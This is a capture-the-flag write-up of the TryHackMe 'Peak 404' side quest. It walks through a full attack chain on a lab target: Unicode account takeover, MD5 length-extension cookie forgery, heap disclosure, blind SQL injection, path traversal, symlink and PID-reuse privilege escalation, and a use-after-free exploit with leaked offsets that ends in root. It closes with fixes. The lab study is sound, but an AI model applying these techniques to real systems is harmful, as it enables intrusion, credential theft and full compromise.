# SQ7: Peak 404 — “Summit Not Found”

> Part of the Advent of Cyber 2026 Sidequest writeup series by Spark.Cakes. Flags, credentials and instance identifiers are redacted.

**TryHackMe Advent of Cyber 2026, Side Quest 7 · Cypher Creek · Boot2Root · Hard**

| | |
|---|---|
| **Author** | Spark.Cakes |
| **Series** | Advent of Cyber 2026 Side Quests |
| **Date** | 15 December 2026 |
| **Operator host** | Parrot OS |
| **Play style** | Solo — both the RED and BLUE paths were climbed on one machine |
| **Final result** | Aurora Beacon lit, root achieved, all 7 flags recovered |

## Contents

- [The flags at a glance](#the-flags-at-a-glance)
- [Tools used](#tools-used)
- [The mountain: attack surface](#the-mountain-attack-surface)
- [Phase 1 — Base camp](#phase-1--base-camp-intranet--permit-office)
- [Phase 2 — Camp Red and Camp Blue](#phase-2--camp-red-and-camp-blue)
- [Phase 3 — High Camp](#phase-3--high-camp-ssh-2201--2202)
- [Phase 4 — The Key Lock](#phase-4--the-key-lock-root--summit-flag)
- [Exit summary](#exit-summary--the-chain-end-to-end)
- [What did not work](#observations-that-did-not-work-and-why)
- [How to fix it](#how-to-fix-it-short)
- [Evidence artefacts](#evidence-artefacts)

## The flags at a glance

| # | Room question | Flag |
|---:|---|---|
| 1 | Camp Red permit | `THM{████████████████████████████████}` |
| 2 | Camp Blue permit | `THM{████████████████████████████████}` |
| 3 | High Camp Red flag (`engineer-red`) | `THM{████████████████████████████████}` |
| 4 | High Camp Blue flag (`engineer-blue`) | `THM{████████████████████████████████}` |
| 5 | RED path's base permit | `THM{████████████████████████████████████}` |
| 6 | BLUE path's base permit | `THM{████████████████████████████████████}` |
| 7 | Summit flag | `THM{████████████████████████████████████}` |

Every permit flag is also the checkpoint token at the Permit Office (tcp/8443):
`GET /redeem?token=THM{...}` returns the next access unlock and, for the L2
permits, the starting SSH credentials for the High Camps.

All six non-root flags were physically stored as ASCII text inserted after the
PNG `IEND` chunk of the respective flag/permit image. A hex dump after `IEND`,
or `strings` on the file, is enough. The summit flag was stored the same way in
`/root/flag5.png`.

> Instance-specific secrets, passwords and addresses from the original run are
> redacted in this version. The techniques, offsets, timings and fingerprints
> needed to reproduce the chain are preserved.

## Tools used

| Tool | Where / why |
|---|---|
| `nmap` 7.95 | Port discovery (`-p-`, `-sV -sC`, service probes) |
| `curl`, `jq` | Intranet, Permit Office, RoutePlanner, admin channel; JSON parsing |
| `ffuf` | Endpoint brute forcing on 8080 and 8443 (SecLists wordlists) |
| `python3` | Every protocol client and exploit (`socket`, `hashlib`, `base64`, `json`, `struct`, `http.client`, `urllib`, `hmac`) |
| `paramiko` | SSH automation as `elf-*`, `engineer-*` (password & key auth) |
| `ssh-keygen` | Operator ED25519 key pairs |
| `git` (`index-pack`, `cat-file`, `count-objects`, `ls-tree`, `verify-pack`, `fsck`) | Recovery of the scrubbed key from a dangling pack |
| `objdump`, `readelf`, `strings`, `xxd`, `file` | Static analysis of `cfg-sign`, `sensorctl`, `keylockd`, `beacon-release` |
| `exiftool`, `file`, `sha256sum` | PNG inspection and evidence hashing |
| `tshark` | Reading the Camp Red capture |
| `bash /dev/tcp`, `nc` | Quick protocol banners |

Custom scripts written for this run:

| Script | Purpose |
|---|---|
| `html2txt.py` | Strip HTML → text for report pages |
| `md5_ext_test.py` | Self-contained MD5 compression + length-extension forge of the `sess` cookie |
| `red_client.py` | MST1 framing client for Camp Red `sensord` |
| `blue_blind.py` | Batched blind-SQLi oracle + binary search (128 waypoints per 30 s cycle) |
| `pid_hunt.py` | Fork loop for the `maintctl` PID-reuse race |
| [`klrace_helper.py`](scripts/klrace_helper.py) | Target-side Key Lock race helper (runs as both engineers) |
| [`race_orch.py`](scripts/race_orch.py) | Orchestrator (SSH, timing, leak/final stages, retries) |
| [`engrun.py`](scripts/engrun.py), `run_beacon.py` | SSH command runner / SUID `beacon-release` wrapper |

## The mountain: attack surface

Initial scan (`nmap -Pn -T4 --top-ports 200`):

```text
22/tcp   open  ssh   OpenSSH 9.6p1 Ubuntu 3ubuntu13.20
8080/tcp open  http  Werkzeug httpd 3.0.1 (Python 3.12.3) — Summit Station Intranet
8443/tcp open  http  Werkzeug httpd 3.0.1 (Python 3.12.3) — Permit Office (JSON API)
```

The rest of the surface was unlocked progressively by permit redemption:

| Port | Service | Opens after |
|---:|---|---|
| 9100 | Camp Red `sensord/3.1` (binary MST1 protocol) | L1-RED permit |
| 9101 | Camp Red admin channel (plain-text `ENROLL` / `DIAG`) | L1-RED permit (same unlock) |
| 9200 | Camp Blue RoutePlanner (Flask/Werkzeug, REST) | L1-BLUE permit |
| 2201 | High Camp SSH (RED) | L2-RED permit |
| 2202 | High Camp SSH (BLUE) | L2-BLUE permit |
| 9400 / 9401 | Key Lock slots (loopback only, inside the host) | Phase 4 |

The Permit Office is the expedition board. Its state endpoints used along the way:

```text
GET  /status                 -> board, tracker, inventory, objective
POST /mode      mode=solo    -> single-player (both paths)
GET  /redeem?token=...       -> redeem permit/checkpoint
POST /pack      item=...     -> record/verify traded key
```

`POST /pack` accepted the three trade artefacts used in phase 3 and validated
them server-side (“checked: it is the right one”):

- `item=enroll` with `serial=4291` + the enrollment secret
- `item=maintop` with the `maint-op/v1` value
- `item=cfgsign` with the `cfg-sign/v2` value

## Phase 1 — Base camp (intranet + Permit Office)

### Summit Station Intranet (8080)

Routes include `/`, `/handbook`, `/login`, `/register`, `/profile`,
`/quartermaster`, `/report/<uuid>` and `/attachments/<uuid>`.

The onboarding report (`/report/onboarding`) hands out the shared read-only
account `guest` / `summit-guest`. As guest, the log shows three public reports
and the line “2 restricted reports are held back from this log.”

`/quartermaster` returns 403 for a normal climber role:

> The quartermaster is away this month. The store opens for anyone holding the
> quartermaster role.

The session cookie is a custom one:

```text
sess = base64url("sid=<32hex>&user=<name>&role=<role>") + "." + <32 hex>
```

### Flag 1 — RED base permit (Unicode NFKC account takeover)

`POST /register` refused plain duplicates (`guest` → *already taken*), but the
uniqueness check and the authentication path disagreed about Unicode
normalisation.

Registration stored/validated the *raw* string for the duplicate test, but the
account was created under the NFKC-normalised name. Authentication normalised
the supplied username the same way.

Registering the fullwidth look-alike of an existing staff name
(`expedition.lead` built with U+FF41-range code points) therefore passed the
“already taken” check, while the new password was written against the existing
normalised account (`user=expedition.lead` in the resulting cookie).

```text
POST /register  username=ｅｘｐｅｄｉｔｉｏｎ．ｌｅａｄ  password=<chosen>
                -> 302 /login?registered=1 ("Account created. Log in below.")
POST /login     username=expedition.lead  password=<chosen>
                -> sess payload: sid=…&user=expedition.lead&role=climber
```

Only `expedition.lead` could see the two restricted incident reports (the same
takeover of `station.ops` did not):

- *Restricted: Key Lock setup notes*
- *RED path safety incident — on the way to sensor station 4*

The second one carries `permit-l1-red.png` as an attachment.

```bash
curl -H "Cookie: sess=…" http://<target>:8080/attachments/<uuid> -o permit-l1-red.png
python3 -c "d=open('permit-l1-red.png','rb').read(); i=d.find(b'IEND'); print(d[i+8:])"
# b'\nTHM{████████████████████████████████}\n'
```

**Flag 1** redeemed → *“permit accepted — tcp/9100 (Camp Red) is now open”*.

### Flag 2 — BLUE base permit (secret-prefix MD5 → length extension → quartermaster)

`/quartermaster` needs `role=quartermaster` in the `sess` cookie. The cookie's
32-hex trailer is a secret-prefix MD5, not an HMAC:

```text
trailer = md5(secret || payload)
```

A candidate-key hunt against rockyou failed, but the construction is a
Merkle–Damgård hash with the secret prepended to the message. A custom MD5
implementation + length-extension test (`md5_ext_test.py`) searched for the
secret length and found a hit at **secret length 16**; the forged cookie was
accepted with HTTP 200 on `/quartermaster`.

The trick: the server parses URL-encoded duplicate parameters and the appended
one wins. Appending `&role=quartermaster` to a valid session keeps the genuine
`sid` and `user` fields intact:

```text
orig payload:   sid=<sid>&user=climber1&role=climber
forged payload: <payload> + md5_padding(16 + len(payload)) + "&role=quartermaster"
new cookie:     base64url(forged_payload) + "." + md5_extend(state, "&role=quartermaster")
```

Result: 200 on `/quartermaster` (the store page shows the user with the
quartermaster role), with a single link to `/quartermaster/permit` →
`permit-l1-blue.png` (“Permit tokens are stored after the image data. Redeem
them at the Permit Office, tcp/8443.”).

```bash
curl -H "Cookie: sess=<forged>" http://<target>:8080/quartermaster/permit -o permit-l1-blue.png
# trailer after IEND: b'\nTHM{████████████████████████████████}\n'
```

**Flag 2** redeemed → *“tcp/9200 (Camp Blue) is now open”*.

### What did not work in phase 1

- `role=` mass assignment at `/register`, `is_admin`, etc. — no effect.
- Login SQL injection — rejected as a normal bad login.
- Overwriting `quartermaster` via the fullwidth trick — that name was not an
  existing account, so registration simply created it with no privileges.
- Extra role/admin cookies or headers — ignored; only the signed payload counts.
- `/report/…` path traversal and SQLi in report IDs — no effect.
- `ffuf` over the intranet with common wordlists found nothing else.

## Phase 2 — Camp Red and Camp Blue

### Camp Red — `sensord/3.1` (tcp/9100) and admin channel (tcp/9101)

The banner documents the MST1 protocol itself: a length-prefixed binary
telemetry protocol with a 12-byte big-endian header.

```text
"MST1" | op | flags | station(u16) | sample_count(u16) | payload_len(u16)
```

Ops: `0x01` HELLO, `0x02` SUBMIT, `0x03` KEYINFO, `0x04` SHARE. Responses use
the same 12-byte header + a 4-byte big-endian real length + that many data
bytes. A protocol note and a capture of legitimate traffic are served on the
same port.

The admin channel on tcp/9101 is plain text:

```text
ENROLL <serial> <token>   # token = first 32 hex chars of
                          # HMAC-SHA256(key = enrollment secret,
                          #             msg = "station-<serial>")
DIAG                      # diagnostic dump, after enrolment
```

KEYINFO notes that station serials and the enrollment secret are held in the
BLUE path's station inventory (Camp Blue), not at Camp Red — the two paths
have to trade.

#### Bug — sample-count validation bypass ⇒ 64 KiB heap disclosure (aiming key)

`sample_count` and `payload_len` are validated against each other. A SUBMIT
with `payload_len` smaller than `sample_count` is normally rejected
(`ERR payload_len.`). Small counts (1, 100, 4097, 65535) always produced that
error — but `sample_count=8192` with `payload_len=0`, and `sample_count=0` or
`8` with `payload_len=0xffff`, bypassed it.

The 16-bit size arithmetic overflowed (a 16-bit truncation bug): the effective
read length became `0x10000` instead of 0.

```text
SUBMIT: op=2 | station=0 | sample_count=8192 | payload_len=0
reply:  MST1 + real_len=65536 + 65536 bytes of un-initialised heap
```

Inside the 64 KiB was the key table (offsets relative to the data block):

```text
0xa3bb  aim-hmac-key/v1 …
0xafa1  aim-hmac-key/v2 …
0xb0c7  "aim-hmac-key/v3 peer=routeplanner.camp-blue"
0xb0ff  <32 raw key bytes>
```

SHA-256 of the v3 key starts with `557ee572`, matching KEYINFO's fingerprint
(`key active aim-hmac-key/v3`, peer `routeplanner.camp-blue`).

This key is needed by the BLUE path: `POST /aim/publish` requires
`mac = HMAC-SHA256(key, solution_string)`.

### Camp Blue — RoutePlanner (tcp/9200)

Docs at `/docs`. Relevant API:

```text
POST /routes/upload?route=<name>     raw GPX body -> stores waypoints
GET  /aggregator                     last/next 30 s cycle
GET  /summary                        statuses of the 128 most recent waypoints
GET  /routes, /routes/<id>
GET  /aim/key                        "key held by RED sensord" (not present here)
GET  /aim/references?dir=refs        reference-dataset browser
POST /aim/publish                    solution=<json>&mac=<hex> (dry_run=1 supported)
GET  /aim/bulletins/<id>/reference   attached reference dataset (bytes)
```

#### Bug A — blind SQL injection in waypoint names (aggregator oracle)

Every named `<wpt>` is indexed. After the next 30 s aggregator cycle its
status in `/summary` is one of `indexed`, `no match`, `failed`:

```text
plain name              -> indexed
name'                   -> failed    (SQL syntax error)
name' OR (1=1)--        -> indexed   (true)
name' OR (1=0)--        -> no match  (false)
```

A classic absolute-blind boolean oracle, evaluable ~128 times per 30 s cycle
(the window of recent waypoints). `blue_blind.py` batch-uploads up to 128
waypoints per cycle with `OR (<expr>) --` conditions and does binary search
over 7 bits per character (ASCII 0..127) — 7 cycles per full string.

Recovered data:

```text
sqlite_master tables : routes, waypoints, summary, bulletins,
                       aggregator_state, stations
stations columns     : station_serial, enroll_secret_fragment, consumed_by, notes
stations row         : 4291 | sensord@camp-red | <64-hex enrollment secret>
notes                : "enrollment token is derived from the serial and this
                        secret by the RED path's collector (sensord, Camp Red);
                        the RED-path player needs this row"
```

#### Bug B — directory traversal in the reference browser + signed bulletin

`GET /aim/references?dir=..` listed one directory up: `../config/` and
`../permit-l2-blue.png`. The publish endpoint did not restrict the `reference`
field to `refs/` — it signed whatever path the solution JSON string contained
(using the RED aiming key leaked from Camp Red):

```text
solution = {"station":4291,"azimuth_mrad":1180,"reference":"../permit-l2-blue.png"}
mac      = hmac_sha256(aiming_key, solution).hexdigest()
POST /aim/publish  solution=…&mac=…  -> {"ok":true,"bulletin":1,…}
GET  /aim/bulletins/1/reference      -> the PNG bytes
# trailer after IEND: b'\nTHM{████████████████████████████████}\n'
```

**Flag 4 (Camp Blue permit)** redeemed → *“tcp/2202 (High Camp Blue, SSH) is
now open”*, plus the `elf-blue` SSH credentials.

### Camp Red — enrolment and DIAG (flag 3)

With serial `4291` and the 64-hex enrollment secret from Camp Blue:

```text
token = HMAC-SHA256(key = <enrollment secret as ASCII hex text>,
                    msg = b"station-4291").hexdigest()[:32]
# the "ascii" variant worked
```

On tcp/9101:

```text
ENROLL 4291 <token>  -> OK station enrolled — DIAG available
DIAG                 -> OK diagnostic dump: permit-l2-red.png (43907 bytes, base64)
```

Decode the blob and read after `IEND`:

```text
b'\nTHM{████████████████████████████████}\n'
```

**Flag 3 (Camp Red permit)** redeemed → *“tcp/2201 (High Camp Red, SSH) is now
open”*, plus the `elf-red` SSH credentials.

At this point the Permit Office tracker shows both camps cleared and the board
moves to phase 3: High Camp.

## Phase 3 — High Camp (SSH 2201 / 2202)

Both ports land on the same host (the same filesystem, different users).
Access is by Unix group:

- `elf-red` is in `path-red` → can read `/opt/red-operator-kit`
  (`sensorctl.5`, `maint-tools.git`)
- `elf-blue` is in `path-blue` → can read `/opt/blue-archive`
  (`maintctl.7`, `bin/cfg-sign`, `incoming/`)

Objectives (from `/status`):

- **RED:** become `engineer-red`; needs the config signing key `cfg-sign/v2`
  (only BLUE can obtain it) and owns the `maint-op/v1` key that BLUE needs.
- **BLUE:** become `engineer-blue`; needs `maint-op/v1` (only RED can obtain it).

### The trade: recovering the two 32-byte keys

#### `maint-op/v1` — from the scrubbed git pack (RED side)

`/opt/red-operator-kit/maint-tools.git` is a bare repo. Reachable history has
4 commits ending in a redaction commit:

```text
c89c3a3  README: record MAINT-131 (key material purged from history)
5e85819  sign-maint-run: document python version
5f01ae6  hook: log the pid of each run
f7320b4  initial import of maintctl tooling
```

Everything reachable is clean. But `git count-objects -v` reports a *garbage
pack*: `objects/pack/pack-b4b927a7dbf5b20fc023ad9dfb3e014f31cd9173.pack`
(3018 bytes, no `.idx`).

Running `git index-pack` on that pack (after pulling it out over SSH) exposes
18 objects, including the pre-redaction commits and two versions of
`keys/maint-op.key`:

```text
blob e96c6d4a…  (pre-redaction):  key = <32-byte maint-op/v1 key>
blob c7cab138…  (post-redaction): key = REDACTED
```

#### `cfg-sign/v2` — deobfuscated out of the archived verifier (BLUE side)

`/opt/blue-archive/bin/cfg-sign` is the archived signing/verification tool.
`objdump -d` shows a 32-byte key reconstructed at runtime, then used as an
HMAC-SHA256 key (ipad `0x36` / opad `0x5c`):

```text
seed = 0x032ae5f8 ^ 0x2709dff9
rdata blob at 0x2280 (32 bytes)
for i in 0..31:
    eax = (eax * 0x19660d + 0x3c6ef35f) mod 2^32
    key[i] = blob[i] ^ (i * 0x3b & 0xff) ^ (eax >> 24)
```

Reproduced in Python and verified locally: `cfg-sign --verify` accepts a
correctly signed template (“signature OK”) and rejects a wrong signature.

### Flag 5 — `engineer-red`: `sensorctl` `.norm` cache symlink

`/usr/local/bin/sensorctl` is setuid `engineer-red`. Its man page
(`sensorctl.5`, RED kit) explains the bundle format:

```text
#!include <path> sig=<hex>     # splice a template
                               # sig = HMAC-SHA256(key = cfg-sign/v2,
                               #                   msg = <path> exactly as written)
```

> After splicing, sensorctl caches a normalised copy of the template alongside
> it, at `<path>.norm`.

Disassembly of `sensorctl`:

```text
open("<bundle>.expanded", O_WRONLY|O_CREAT|O_TRUNC|O_NOFOLLOW)
    -> "refusing to write through a symlink"
open("<template>.norm",   O_WRONLY|O_CREAT|O_TRUNC)
    -> follows symlinks (bug)
```

The spool output is protected, but the cache write is not. The templates
directory is writable by `elf-red` (group `sensor-ops`), so:

```text
/var/lib/sensor/templates/redpwn.tpl       = <operator ED25519 pubkey>
/var/lib/sensor/templates/redpwn.tpl.norm -> /home/engineer-red/.ssh/authorized_keys
bundle: #!include /var/lib/sensor/templates/redpwn.tpl sig=<HMAC(cfg-sign/v2, path)>

sensorctl --import /tmp/redpwn.bundle
# sensorctl: cached normalised template: /var/lib/sensor/templates/redpwn.tpl.norm
# sensorctl: imported /tmp/redpwn.bundle (…)
```

The write was performed with euid `engineer-red` (setuid), so
`~/.ssh/authorized_keys` now contains the operator key:

```bash
ssh -i eng_red_key engineer-red@<target> -p 2201
# uid=… (engineer-red), ~ contains flag3.png and KEYLOCK-NOTES.txt
```

`flag3.png` trailer after `IEND` gives **flag 5 (High Camp Red)**.
`~/KEYLOCK-NOTES.txt` (RED side) describes the Key Lock (phase 4).

### Flag 6 — `engineer-blue`: `maintctl` PID-reuse race

`/usr/local/sbin/maintctl` is `rwx--x--- root engineer-blue` (711, not
readable) and owns a world-writable Unix socket:

```text
srw-rw-rw- 1 engineer-blue engineer-blue /run/maintctl/maintctl.sock
```

`maintctl.7` (BLUE archive) says:

- Callers are authorised by PID: *“only a pid that maintctl itself handed out
  to one of its own maint-helper processes is accepted”*.
- `MAINT-RUN <pid> <mac>` is the only work verb;
  `mac = HMAC-SHA256(maint-op/v1, "MAINT-RUN <pid>")` (ASCII, decimal pid).
- The hook installs `/opt/blue-archive/incoming/operator.pub` for
  `engineer-blue`.

The service spawns a maint-helper every ~2 s; the audit log
(`/var/log/maintctl.audit`, readable by `elf-blue`) is full of
`helper spawned pid=NNNN` lines. The kernel `pid_max` on the box is only
**4096**, so PIDs wrap quickly and stale helper PIDs are reachable with a fork
storm from a non-privileged user.

Steps (all as `elf-blue`):

1. Drop the operator ED25519 pubkey in
   `/opt/blue-archive/incoming/operator.pub` (group-writable by `path-blue`).
2. Fork loop:
   - child forks and connects to `/run/maintctl/maintctl.sock`;
   - if the reply is `ERR caller pid N is not an authorised maintenance
     helper`, the child exits (not our pid) and we repeat;
   - otherwise (no immediate denial = our pid is in the authorised set), send
     `MAINT-RUN <my pid> <HMAC-SHA256(maint-op/v1, "MAINT-RUN <pid>")>`.

Hit after **3694 forks (~4.5 s)**, pid 3789:

```text
OK running maintenance hook as engineer-blue
OK hook dispatched
```

The hook installed the key → SSH as `engineer-blue` on port 2202.
`flag4.png` trailer after `IEND` gives **flag 6 (High Camp Blue)**.

Both flags redeemed via `/redeem?token=…` recorded the High Camp checkpoints.

## Phase 4 — The Key Lock (root + summit flag)

After both engineers are obtained, the Permit Office objective is *“Open the
Key Lock”*. `~/KEYLOCK-NOTES.txt` on both engineer accounts describes it:

```text
Key Lock 2 — RED key slot, tcp/9400 (loopback, this machine only)
SYNC          server clock (ns)
TURN [label]  turn your key; it is held for the other key
ABORT         withdraw the other engineer's held turn
NOTE <hex>    leave a handover note (up to 80 bytes)
READ          read the other engineer's note
```

Slots: 9400 (RED, only uid `engineer-red`), 9401 (BLUE, only
`engineer-blue`). The daemon `/usr/local/sbin/keylockd` runs as root,
`Restart=always`, and prints at startup:

```text
keylockd 2: red=9400 (uid …) blue=9401 (uid …) hold=12ms gap=4ms
```

(binary constants: `push 0xc` = 12 ms hold, `push 0x4` = 4 ms gap; ports
`0x24b8`/`0x24b9`.)

### Static analysis of `keylockd`

Obtained as `engineer-blue`/`engineer-red` — it is world-readable — and
disassembled with `objdump -d -M intel`.

`TURN [label]` creates a turn record (heap object) and blocks waiting for the
other slot, holding the key for 12 ms. If both slots are “turned” inside that
window, the waking thread prints:

```text
BOTH KEYS TURNED — release policy '<name>' applied to <path> (mode <octal>).
```

then calls `chown(path, uid, gid); chmod(path, mode)` from a policy struct.
`policy` is a global pointer, normally `base+0x5be0`, a static struct:

```c
struct policy {
    const char *name;  // base+0x4160 -> "standard"
    uint32_t    uid;   // 0
    uint32_t    gid;   // 0
    uint32_t    mode;  // 0x1ed = 0755
    uint32_t    pad;
    const char *path;  // base+0x4169 -> "/usr/local/bin/beacon-release"
};
```

If `mode & 0x800` (setuid), the daemon also writes the progress marker
`/run/peak404-progress/summit` — i.e. the challenge's win condition is a
policy with the setuid bit.

After both keys are seen, the thread sleeps **4 ms** (the gap) before applying
the policy. In that window:

- `ABORT` (from either slot) frees the other slot's held turn record
  (`free(held[i]); held[i] = NULL`);
- a `NOTE <hex>` allocates and copies attacker bytes (up to 80 bytes) — and can
  reuse the just-freed record chunk (tcache);
- the waking thread then dereferences its record pointer again — the classic
  **use-after-free**.

The record uses offset `+8` to store the tag string (`"TURN"` vs `"BOTH"`) and
offset `+0x30` (48) for a pointer that is used as the policy pointer once the
record is seen as `BOTH`.

That gives an attacker-controlled “fake record” → an arbitrary policy pointer
→ arbitrary `chown`/`chmod` with attacker-looking structs.

### The exploit (`klrace_helper.py` + `race_orch.py`)

Two cooperating sessions per engineer (one TURN socket + one control socket),
all over `127.0.0.1` via SSH command execution on the host. Timing uses the
host `CLOCK_MONOTONIC` (shared by both engineers; `SYNC` returns the same
clock in ns):

```text
t0        RED  sends TURN (slot 9400) — record R allocated and held
t0 + 2 ms BLUE sends TURN (slot 9401) — both keys turned -> BOTH handler starts
t0 + 4 ms control socket sends ABORT (+ NOTE) during the 4 ms gap
```

Three leaks (each ~1 s; retried with cool-downs after a failed/locked attempt,
because a failed attempt locks the attacker's slot for 3 s):

**Leak A — low 32 bits of the PIE base.** `ABORT` frees BLUE's record; a
49-byte `NOTE` reclaims it with `"BOTH"` at `+8` and `0xE8` at `+48` (only the
low byte of the stale policy pointer gets overwritten →
`base+0x5be0` ⇒ `base+0x5be8`). BLUE's waking thread now treats that chunk as a
BOTH record pointing at the shifted policy struct:

```text
BOTH KEYS TURNED — release policy '(null)' applied to RED (mode 6202210551).
6202210551 (oct) = 0x32091169 = base_low32 + 0x4169   (path field read as mode)
=> base_low32 = 0x3208d000
```

(A second independent run repeated the same octal value for confirmation.)

**Leak B — full 64-bit PIE base.** Same write, but put `base_low32 + 0x6008`
in the low 32 bits of the record's pointer slot (the global at `0x6008` is a
self-pointer = `base+0x6008`, a `__dso_handle`-style qword in `.data`). The
name field bytes then leak the full base:

```text
base = 0x5fc93208d000
```

**Leak C — a heap address** from the held-turn table (`.bss` at
`base+0x60c0`):

```text
BOTH KEYS TURNED — release policy '' applied to (null) (mode 10355472000).
10355472000 (oct) = 0x43b67400 = low32(held[0])
=> r = 0x5fc943b67400   (delta +0x11ada400 from base)
```

**Fake policy.** With the PIE base known, the helper builds a 32-byte struct
and stores it with a `NOTE`:

| Field | Value |
|---|---|
| `name` | `base+0x4160` (`"standard"`) |
| `uid` | 0 |
| `gid` | 0 |
| `mode` | `0x9ED` (04755, setuid bit set) |
| `pad` | 0 |
| `path` | `base+0x4169` (`"/usr/local/bin/beacon-release"`) |

**Final race.** RED TURN at `t0`, BLUE TURN at `t0+2 ms`; at `t0+4 ms` RED's
control sends `ABORT` (drops BLUE's record), BLUE's control sends `ABORT`
(drops RED's record) + a 56-byte `NOTE` that reclaims the freed record and
contains `"BOTH"` at `+8` and `r` (the fake policy address) at `+0x30`. The
waking thread reads `BOTH`, follows `policy = r`, and applies it:

```text
red turn reply:  BOTH KEYS TURNED — release policy 'standard' applied to
                 /usr/local/bin/beacon-release (mode 4755).
blue turn reply: FAILED — turn … expired …; this key slot is locked for 3 seconds.
                 (blue was the loser of the race; its abort still freed the RED record)
```

`/status` and the filesystem confirm the win:

```bash
ls -l /usr/local/bin/beacon-release
# -rwsr-xr-x 1 root root 16224 /usr/local/bin/beacon-release

ls -la /run/peak404-progress/
# blue-engineer, red-engineer, summit   <- summit contains "1\n"
```

### Root and the summit flag

`/usr/local/bin/beacon-release` is now SUID root. Running it (as
`engineer-red`, with a script piped to stdin) executes as root:

```bash
/usr/local/bin/beacon-release < rootcmd.sh
# id        -> uid=0(root) gid=0(root) …
# ls -la /root -> -r-------- 1 root root 42215 flag5.png
```

`flag5.png` trailer after `IEND` gives **flag 7 (Summit)**.

The Permit Office board then shows `summit: true`, the objective *“The Aurora
Beacon is lit”* and all phases cleared.

## Exit summary — the chain end to end

```text
8080 intranet
  NFKC fullwidth registration -> expedition.lead -> restricted report
  -> attachment -> permit-l1-red.png trailer -> FLAG 1

8080 intranet
  secret-prefix MD5 sess cookie -> length extension (+role=quartermaster)
  -> /quartermaster/permit -> permit-l1-blue.png trailer -> FLAG 2

9100 sensord
  sample_count overflow -> 64 KiB heap -> aim-hmac-key/v3

9200 RoutePlanner
  GPX waypoint-name blind SQLi (aggregator oracle) -> station 4291 secret
  ?dir=.. traversal + signed /aim/publish with ../permit-l2-blue.png
  -> bulletin attachment -> FLAG 4

9101 admin
  ENROLL 4291 HMAC(secret, "station-4291")[:32] -> DIAG -> base64 PNG -> FLAG 3

2201/2202 SSH
  git garbage pack -> maint-op/v1
  cfg-sign deobfuscation -> cfg-sign/v2

  sensorctl .norm symlink cache write
  -> engineer-red authorized_keys -> FLAG 5

  maintctl PID reuse (pid_max 4096) + incoming/operator.pub
  -> engineer-blue -> FLAG 6

keylockd
  UAF in the 4 ms gap between 12 ms key holds
  -> fake policy pointer -> 04755 beacon-release (SUID root)
  -> /root/flag5.png trailer -> FLAG 7 + root
```

## Observations that did not work (and why)

- **Phase 1 login/registration mass assignment:** `role=quartermaster`,
  `is_admin=1`, etc. were ignored. Only the signed cookie's role mattered.
- **Brute-forcing the session MAC key offline:** rockyou + a candidate list
  did not find the 16-byte secret; the length extension made it unnecessary.
- **SQL injection in `/report/<id>` and `/login`:** no error/boolean
  difference; report ids are UUID lookups.
- **`ffuf` against 8080/8443** with common wordlists: no extra routes.
- **Direct symlink at the spool output:** blocked by `O_NOFOLLOW`
  (“refusing to write through a symlink”); only the `.norm` cache path lacks it.
- **`maintctl` requests without an authorised pid:** answered immediately with
  `ERR caller pid … is not an authorised maintenance helper` — which worked as
  a race indicator.

## How to fix it (short)

1. **Normalise before any uniqueness check** — use the same NFKC form for
   display name and lookup; do not let a fullwidth twin register.
2. **Sessions:** use a proper HMAC / signed cookie (e.g. `itsdangerous`);
   never a secret-prefix hash; reject duplicate parameters.
3. **Do not append secrets to images after `IEND`**; store flags server-side.
4. **`sensord`:** validate `payload_len` vs `sample_count` with a wider type
   (`size_t`) and an explicit bound; zero the reply buffer; never send
   un-initialised memory.
5. **RoutePlanner:** parameterised SQL only; never build SQL from waypoint
   names; enforce reference containment via `realpath()` under `refs/` and
   sign only server-approved values.
6. **Git:** after a redaction, run `git gc --prune=now --aggressive` / rewrite
   history and delete old packs; rotate the exposed key.
7. **`sensorctl`:** open cache files with `O_NOFOLLOW|O_EXCL` (or
   `openat` + `renameat`), and write in a directory not writable by the caller.
8. **`maintctl`:** never authorise by PID — use `SO_PEERCRED` against a
   per-connection token, or an allowlist of executables; restrict the socket
   to the owner; rotate the key.
9. **`keylockd`:** after the 4 ms gap, re-validate the record (reacquire the
   lock, check the held pointers are still non-NULL); do not use freed memory;
   drop privileges after the `chown`/`chmod`; make the policy table read-only.

## Evidence artefacts

| Artefact | Value |
|---|---|
| `flag5.png` sha256 | `2d1fa88fd82cae1bd0d5888e33da44adaa46a3db6311d0bd65a8a7086f38cb21` |
| Key Lock PIE base | `0x5fc93208d000` |
| Held record (heap) | `0x5fc943b67400` |
| Final `beacon-release` mode | `4755` (`-rwsr-xr-x`) |
| Session forge | MD5 length extension, secret length = 16 |
| `maintctl` race | hit after 3694 forks (~4.5 s), pid 3789 |
| Key Lock timing | 12 ms hold, 4 ms gap |

All flag values are redacted above.

— spark.cakes

---

## Series navigation

[← SQ6](https://github.com/its-sparky/SQ6-AoC-2026-The-Matryoshka_writeup) · [SQ8 →](https://github.com/its-sparky/SQ8-AoC-2026-The-Stream_writeup)
